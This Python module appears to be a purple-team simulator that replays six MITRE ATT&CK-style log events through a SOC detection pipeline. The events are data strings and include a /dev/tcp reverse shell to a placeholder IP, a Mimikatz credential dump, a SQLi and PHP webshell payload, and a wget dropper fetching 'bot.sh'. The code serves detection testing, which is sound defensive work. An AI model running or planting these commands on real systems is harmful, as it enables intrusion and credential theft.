"""Purple Team Attack Simulator to validate 100% Blue Team detection & SOAR coverage."""

from __future__ import annotations

from typing import Any

from aegissoc.pipeline import AegisPipeline


class PurpleTeamSimulator:
    """Safely replay 6 realistic MITRE ATT&CK scenarios through AegisPipeline."""

    def __init__(self, pipeline: AegisPipeline) -> None:
        self.pipeline = pipeline

    def run_all_scenarios(self) -> dict[str, Any]:
        """Execute all 6 Blue Team validation scenarios and return summary stats."""
        total_events = 0
        total_alerts = 0
        scenarios_triggered: list[str] = []

        # 1. SSH Brute Force + Account Compromise (T1110.001 + T1078)
        bf_ip = "185.220.101.42"
        for i in range(5):
            _, alerts = self.pipeline.ingest(
                "linux_auth",
                f"Dec 16 18:00:0{i} linux-srv-01 sshd[1024]: Failed password for invalid user admin from {bf_ip} port 5123{i} ssh2",
            )
            total_events += 1
            total_alerts += len(alerts)
        _, comp_alerts = self.pipeline.ingest(
            "linux_auth",
            f"Dec 16 18:00:10 linux-srv-01 sshd[1024]: Accepted password for admin from {bf_ip} port 51239 ssh2",
        )
        total_events += 1
        total_alerts += len(comp_alerts)
        scenarios_triggered.append("T1110.001 / T1078: SSH Brute Force & Account Compromise")

        # 2. Encoded PowerShell + Reverse Shell (T1059.001 + YARA)
        _, ps_alerts = self.pipeline.ingest(
            "sysmon",
            {
                "host_name": "win-wks-04",
                "user_name": "jdoe",
                "src_ip": "10.10.14.22",
                "process_name": "powershell.exe",
                "command_line": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABbash -i >& /dev/tcp/203.0.113.66/4444",
            },
        )
        total_events += 1
        total_alerts += len(ps_alerts)
        scenarios_triggered.append("T1059.001: Encoded PowerShell & Reverse Shell (Sigma + YARA)")

        # 3. Credential Dumping via Mimikatz (T1003)
        _, cred_alerts = self.pipeline.ingest(
            "sysmon",
            {
                "host_name": "win-dc-01",
                "user_name": "svc_backup",
                "src_ip": "10.10.14.22",
                "process_name": "cmd.exe",
                "command_line": "mimikatz.exe \"sekurlsa::logonpasswords\" exit",
            },
        )
        total_events += 1
        total_alerts += len(cred_alerts)
        scenarios_triggered.append("T1003: OS Credential Dumping (Mimikatz)")

        # 4. Web SQLi & PHP Webshell Dropper (T1190 + T1505.003)
        _, web_alerts = self.pipeline.ingest(
            "web",
            {
                "host_name": "web-prod-01",
                "src_ip": "45.155.205.99",
                "method": "POST",
                "path": "/upload.php",
                "status": 200,
                "payload": "UNION SELECT 1,2,3; eval($_POST['cmd']);",
            },
        )
        total_events += 1
        total_alerts += len(web_alerts)
        scenarios_triggered.append("T1190 / T1505.003: Web SQLi & PHP Webshell")

        # 5. Suricata C2 Beacon + Multi-Port Scan (T1071 + T1046)
        c2_ip = "194.26.135.84"
        for port in [22, 80, 443, 8443]:
            _, net_alerts = self.pipeline.ingest(
                "suricata",
                {
                    "host": "ids-sensor-01",
                    "src_ip": c2_ip,
                    "dest_ip": "10.10.20.15",
                    "dest_port": port,
                    "proto": "TCP",
                    "alert": {"signature": "ET MALWARE Cobalt Strike C2 Beacon"},
                    "dns": {"rrname": "evil-c2-panel.example"},
                },
            )
            total_events += 1
            total_alerts += len(net_alerts)
        scenarios_triggered.append("T1071 / T1046: Suricata C2 Beacon & Port Scan")

        # 6. Cowrie Deception Honeypot Trap (T1046)
        _, hp_alerts = self.pipeline.ingest(
            "cowrie",
            {
                "sensor": "honeypot-ssh-01",
                "eventid": "cowrie.command.input",
                "src_ip": "203.0.113.66",
                "username": "root",
                "input": "wget http://dropper-stage2.example/bot.sh && chmod +x bot.sh",
            },
        )
        total_events += 1
        total_alerts += len(hp_alerts)
        scenarios_triggered.append("Deception: Cowrie Honeypot Intrusion Trap")

        return {
            "events_ingested": total_events,
            "alerts_generated": total_alerts,
            "scenarios": scenarios_triggered,
            "metrics": self.pipeline.store.get_metrics(),
        }
